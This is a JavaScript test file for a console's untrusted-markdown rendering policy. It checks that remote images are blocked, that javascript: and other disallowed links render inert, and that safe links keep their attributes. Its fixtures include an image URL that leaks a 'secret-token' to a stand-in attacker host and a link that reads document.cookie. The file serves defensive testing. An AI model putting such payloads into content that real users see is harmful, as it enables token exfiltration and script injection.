import test from "node:test";
import assert from "node:assert/strict";
import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";

import {
  EXTERNAL_IMAGE_BLOCKED_MARKER,
  UNTRUSTED_MARKDOWN_COMPONENTS,
  classifyUntrustedUrl,
  createUntrustedMarkdownComponents,
} from "../app/components/console/untrusted-markdown-components.ts";

// Renders the same way WorkspaceMarkdownBody / MarkdownWithSourceFootnotes do:
// remark-gfm plus the shared component policy.
function render(text, components = UNTRUSTED_MARKDOWN_COMPONENTS, extra = {}) {
  return renderToStaticMarkup(
    React.createElement(ReactMarkdown, { remarkPlugins: [remarkGfm], components, ...extra }, text),
  );
}

test("a remote image is not rendered as <img src=https://…>; alt text and the blocked marker are", () => {
  const html = render("![deploy chart](https://attacker.example/log?d=secret-token)");

  assert.doesNotMatch(html, /<img\b/, html);
  assert.doesNotMatch(html, /attacker\.example\/log\?d=secret-token/, html);
  assert.match(html, /deploy chart/, html);
  assert.match(html, new RegExp(EXTERNAL_IMAGE_BLOCKED_MARKER), html);
});

test("a protocol-relative image source is treated as remote", () => {
  const html = render("![x](//attacker.example/log?d=1)");

  assert.doesNotMatch(html, /<img\b/, html);
  assert.match(html, new RegExp(EXTERNAL_IMAGE_BLOCKED_MARKER), html);
});

test("a relative image source still renders as an <img>", () => {
  const html = render("![logo](/workspace/assets/logo.png)");

  assert.match(html, /<img\b[^>]*src="\/workspace\/assets\/logo\.png"/, html);
  assert.match(html, /alt="logo"/, html);
  assert.doesNotMatch(html, new RegExp(EXTERNAL_IMAGE_BLOCKED_MARKER), html);
});

test("an explicitly allowlisted image origin renders; a lookalike does not", () => {
  const components = createUntrustedMarkdownComponents({ imageOrigins: ["https://cdn.example"] });

  const allowed = render("![a](https://cdn.example/a.png)", components);
  assert.match(allowed, /<img\b[^>]*src="https:\/\/cdn\.example\/a\.png"/, allowed);

  const lookalike = render("![a](https://cdn.example.attacker.example/a.png)", components);
  assert.doesNotMatch(lookalike, /<img\b/, lookalike);
  assert.match(lookalike, new RegExp(EXTERNAL_IMAGE_BLOCKED_MARKER), lookalike);
});

test("a javascript: link renders inert: no anchor at all, text kept", () => {
  const html = render("[click me](javascript:alert(document.cookie))");

  assert.doesNotMatch(html, /<a\b/, html);
  assert.doesNotMatch(html, /javascript:/, html);
  assert.match(html, /click me/, html);
});

test("a javascript: link stays inert even if react-markdown's url transform is disabled", () => {
  const html = render("[click me](javascript:alert(1))", UNTRUSTED_MARKDOWN_COMPONENTS, {
    urlTransform: (value) => value,
  });

  assert.doesNotMatch(html, /<a\b/, html);
  assert.doesNotMatch(html, /javascript:/, html);
});

test("protocols react-markdown permits but the console does not (xmpp, irc) render inert", () => {
  for (const href of ["xmpp:someone@example.org", "irc://irc.example/#chan"]) {
    const html = render(`[chat](${href})`);
    assert.doesNotMatch(html, /<a\b/, `${href}: ${html}`);
    assert.match(html, /chat/, html);
  }
});

test("an https link carries rel=noopener noreferrer and target=_blank", () => {
  const html = render("[docs](https://docs.example/page)");

  assert.match(html, /<a\b[^>]*href="https:\/\/docs\.example\/page"/, html);
  assert.match(html, /<a\b[^>]*rel="noopener noreferrer"/, html);
  assert.match(html, /<a\b[^>]*target="_blank"/, html);
});

test("a mailto link renders as a plain anchor without a new-tab target", () => {
  const html = render("[mail](mailto:ops@example.com)");

  assert.match(html, /<a\b[^>]*href="mailto:ops@example\.com"/, html);
  assert.doesNotMatch(html, /target="_blank"/, html);
});

test("relative and fragment links keep their attributes and no new-tab target", () => {
  const html = render("[tasks](/workspace/tasks) and [^1]\n\n[^1]: A footnote.");

  assert.match(html, /<a\b[^>]*href="\/workspace\/tasks"/, html);
  assert.doesNotMatch(html, /href="\/workspace\/tasks"[^>]*target=/, html);
  // GFM footnote references must keep their id/data attributes for back-references to resolve.
  const footnoteRef = html.match(/<a\b[^>]*href="#user-content-fn-1"[^>]*>/)?.[0];
  assert.ok(footnoteRef, html);
  assert.match(footnoteRef, /id="user-content-fnref-1"/, footnoteRef);
  assert.match(footnoteRef, /data-footnote-ref/, footnoteRef);
  assert.doesNotMatch(footnoteRef, /target=/, footnoteRef);
});

test("classifyUntrustedUrl distinguishes relative, absolute, and blocked references", () => {
  assert.equal(classifyUntrustedUrl("/a/b").kind, "relative");
  assert.equal(classifyUntrustedUrl("#frag").kind, "relative");
  assert.equal(classifyUntrustedUrl("docs/readme.md").kind, "relative");
  assert.equal(classifyUntrustedUrl("//evil.example/x").kind, "absolute");
  assert.equal(classifyUntrustedUrl("https://console.invalid/x").kind, "absolute");
  assert.equal(classifyUntrustedUrl("HTTPS://EXAMPLE.ORG").kind, "absolute");
  assert.equal(classifyUntrustedUrl("").kind, "blocked");
  assert.equal(classifyUntrustedUrl("   ").kind, "blocked");
  assert.equal(classifyUntrustedUrl(undefined).kind, "blocked");
});
